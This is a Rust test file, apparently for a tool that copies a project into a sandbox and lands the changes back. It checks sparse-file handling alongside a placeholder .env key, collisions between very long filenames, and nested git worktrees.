/// A file of holes says it is larger than the disk. It takes no room there,
/// takes none here, and is not read for keys byte by byte.
#[test]
fn a_file_of_holes_comes_home_with_them() {
    let world = world(&[(".env", &format!("STRIPE_KEY={STRIPE}\n"))]);
    let (copy, _) = world.copy();
    let size = 8 << 40;
    let file = std::fs::File::create(copy.work.join("data.mdb")).unwrap();
    if file.set_len(size).is_err() {
        return; // This disk takes no file as large as that.
    }
    std::os::unix::fs::FileExt::write_all_at(&file, b"end", size - 3).unwrap();
    world.land(&copy, &[]);
    let landed = world.project.join("data.mdb").metadata().unwrap();
    assert_eq!(landed.len(), size);
    assert!(landed.blocks() < 1000, "{}", landed.blocks());
}

#[test]
fn a_name_that_is_as_long_as_a_disk_allows_gets_a_second_one() {
    let name = "\u{e4}".repeat(127);
    let world = world(&[(&name, "a\n")]);
    let (copy, _) = world.copy();
    World::boxed(&copy, &[(&name, Some("box\n"))]);
    change(&world.project, &[(&name, Some("mine\n"))]);
    let landed = world.land(&copy, &[]);
    assert_eq!(read(&world.project, &name), "mine\n");
    assert_eq!(read(&world.project, landed.beside[0].1.to_str().unwrap()), "box\n");
}

#[test]
fn a_nested_checkout_is_never_read_as_deleted() {
    let world = World::new();
    common::git(&world.project, &["worktree", "add", "-q", ".worktrees/fix"]);
    put(&world.project, ".worktrees/fix/mine.txt", "mine\n");
    let (copy, _) = world.copy();
    let boxed = copy.work.join(".worktrees/fix");
    assert!(Homecoming::look(&copy).unwrap().is_empty());
    put(&boxed, "mine.txt", "box\n");
    let landed = world.land(&copy, &[]);
    assert_eq!(held(&landed), [".worktrees/fix/mine.txt"]);
    std::fs::remove_dir_all(copy.work.join(".worktrees")).unwrap();
    world.land(&copy, &[]);
    assert_eq!(read(&world.project, ".worktrees/fix/mine.txt"), "mine\n");
}
